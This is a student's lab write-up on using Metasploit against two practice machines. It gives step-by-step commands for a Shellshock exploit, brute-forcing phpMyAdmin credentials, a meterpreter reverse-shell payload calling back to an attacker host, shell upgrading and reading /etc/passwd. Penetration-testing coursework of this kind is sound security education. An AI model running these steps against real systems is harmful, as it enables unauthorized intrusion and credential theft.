## Introduction

For this week the Metasploit framework was used for exploiting cupcake and nancurinir again. 

- [General Metasploit commands](https://github.com/ecrawford-0/tech-journal/wiki/SEC-335-week-11/#general-metasploit-commands)
- [Cupcake Exploitation Walkthrough](https://github.com/ecrawford-0/tech-journal/wiki/SEC-335-week-11/#cupcake-walkthrough)
- [Nancurinir Exploitation Walkthrough](https://github.com/ecrawford-0/tech-journal/wiki/SEC-335-week-11/#nancurinir-walkthrough)
- [Reflection](https://github.com/ecrawford-0/tech-journal/wiki/SEC-335-week-11/#reflection)

## General Metasploit commands
To start Metasploit use the following command 
```
sudo msfconsole
```

After to search through Metasploit use the search command. This can be used to find related exploit for something such as phpmyadmin 
```
search [enter phrase here]
```

Once a module to use has been decided select the module
```
select [module name]
```
Then its best to list out the options for said module as each one is unique and can do many different things
```
options
```
For most modules these options will need to be changed in some capacity depending on what the pentester wants. To change an option use `set` command
```
set [option name] [new value] 
```

After the options for the modele are set. if an exploit module was used, then a payload will be used. After selecting the payload use the `show payloads` command to see other payloads compatible with the exploit.
```
show payloads
```
Now that the options and payloads were set its ready to try run the exploit. Although a neat feature for some modules is they can check to see if a host is even vulnerable to a particular exploit using the following command
```
check
```

If the result says the host appears vulnerable, or for any modules which don't support checking the next phase is to run the metasploit module against the target
```
exploit
```
If everything went correctly then the module will work. For exploit modules it may drop the payload on the target which could've been a reverse shell. This will allow the pentester to execute commands on the target system. With metasploit there can be several sessions to push a current session into the background use the following command 
```
background
```
To view all the current sessions active use the following command 
```
sessions -i
```
Then to select a particular session use the following command 
```
sessions -i [id number]
```

## Cupcake Walkthrough

For this first demonstration metasploit was used to leverage the shell-shock vulnerability on cupcake. First Metasploit was started as sudo.

![start metasploit](https://user-images.githubusercontent.com/61421800/142649019-63152baf-f909-4a27-be15-ab3aaf52b96f.PNG)

After the module exploit/multi/http/apache_mod_cgi_bash_env_exec was used. 

![use-exploit](https://user-images.githubusercontent.com/61421800/142650321-f7909366-f91f-4cab-aa0c-6a59699d8fcb.PNG)
The RHOSTS and TARGETURI were also changed.
```
set RHOSTS 10.0.5.23
set TARGETURI /cgi-bin/status
```

Next the exploit was run against the target and it succeeded. Then the session was put into the background temporarily.    

![run-exploit-set-background](https://user-images.githubusercontent.com/61421800/142649626-172e2bc5-ea3f-4081-9c32-cda6f1f40941.PNG)

After the original session was selected again.

![go-back-to-sessions](https://user-images.githubusercontent.com/61421800/142650884-7947f4a2-a9bb-4ae6-8528-b023068eeddc.PNG)

Next a shell was accessed with the following command.
```
shell
```
By default the shell doesn't look the best, to create a bin/bash sell with the python code
```
python -c 'import pty; pty.spawn("/bin/bash")'
```

![default-shell](https://user-images.githubusercontent.com/61421800/142655444-d9d128a8-a84c-4cc2-bf1d-2d580ee178d5.PNG)


From here privilege escalation can occur with dirty cow and eventually can get root access

![root-flag](https://user-images.githubusercontent.com/61421800/142656240-ad4d3672-ee5f-4ddb-8439-84a1f3b249d0.PNG)



## Nancurinir Walkthrough

Next metasploit was used to exploit the nancurinir machine. To get a foothold on the machine.  First I searched for the phpmyadmin related modules. 
![search-phpmyadmin](https://user-images.githubusercontent.com/61421800/142663884-fe048cb5-d845-4cda-ba71-1f0ea4a01328.PNG)

The first module that can be used is the auxiliary/scanner/http/phpmyadmin_login  which can be used to find the credentials for phpmyadmin.

![use-php-scanner](https://user-images.githubusercontent.com/61421800/142782289-290f778e-643e-42fb-92d5-9e9c5a838696.PNG)

Next the options where set to be the following 
```
set PASS_File mangled_list.txt
set RHOSTS 10.0.5.32
set STOP_ON_SUCCESS true
set TARGETURI /phpmyadmin/index.php
sey USER_File user-list.txt
```
![set-scanner-options](https://user-images.githubusercontent.com/61421800/142782293-b40d501c-6471-4d8d-92a1-6d0cdf0fd985.PNG)

After the settings where changed this is what the options looked like before running the exploit.

![final-options](https://user-images.githubusercontent.com/61421800/142782297-037363b9-f8de-480a-8e2e-89d775f687fd.PNG)

I then tried to check if this module would work with the `check` command, and it looks like it will succeed.


![check](https://user-images.githubusercontent.com/61421800/142663895-9a87951d-93a9-4f53-b182-13d83795b464.PNG)

After the module ran for a few minutes and was able to successfully find credentials for phpmyadmin. 

![find-password](https://user-images.githubusercontent.com/61421800/142782299-be49a62a-2f62-4ff5-81bb-b19c19a986dc.PNG)


After the credentials I used the exploit/multi/http/phpmyadmin_lfi_rce module for remote code execution.

![use-exploit](https://user-images.githubusercontent.com/61421800/142663883-e482f0f8-b8a4-4b2f-bcaa-d2c1b36e2d0c.PNG)

I also looked at the other payloads which could be used with this particular exploit.

![show-payloads](https://user-images.githubusercontent.com/61421800/142664310-33d4475d-98cb-46a5-8982-692db5ee3531.PNG)

After looking through the payloads I kept it as the same payload which was php/meterpreter/reverse_tcp

![set-paylaod](https://user-images.githubusercontent.com/61421800/142664317-527039e6-cbfd-421e-9667-e712ce1f7af3.PNG)

Next I set the options to be appropriate.
```
set PASSWORD gl@mdr1ng
set RHOSTS 10.0.5.32
set USERNAME gandalf
set LHOST 10.0.99.106
```

![set-options](https://user-images.githubusercontent.com/61421800/142663880-8b7fe83a-c11a-40c3-b136-879e3d31fa52.PNG)

The screenshot below shows the final settings used for this exploit.

![true-options](https://user-images.githubusercontent.com/61421800/142663887-3d345317-c4bb-4b0c-ba8e-bc8edc822777.PNG)

Finally I ran the exploit and it started working and th session was initiated with the target. I then created a shell on the target machine.

![options-running](https://user-images.githubusercontent.com/61421800/142663886-14eae3ca-b3d7-4215-80b4-5fd167da9089.PNG)

After initiating the shell I spawned a `bin/bash` shell with the following python command
```
python3 -c 'import pty; pty.spawn("/bin/bash")'
```
After I printed out the contents of `/etc/passwd` on the system. 

![get-shell](https://user-images.githubusercontent.com/61421800/142663891-166ba719-daad-4d1d-8054-0baa683416a4.PNG)

Next I printed out the contents of the `user-flag.txt` located in `/home/gandalf/`

![user-flag](https://user-images.githubusercontent.com/61421800/142663893-28d7873d-6843-42f1-8c0a-b1bdb235f57e.PNG)




## Reflection

Metasploit is a very powerful tool compared to using a framework it can be faster than manually exploiting a target. Although the biggest drawback is to know what exactly each other different Metasploit modules will do because not all of them would work, or some could even break the whole system if not careful enough. I did use metasploit a little from the previous exercise of exploiting Nancurinir although I wasn't sure how the exploit modules worked so I only used an auxiliary module to search for the phpmyadmin password. 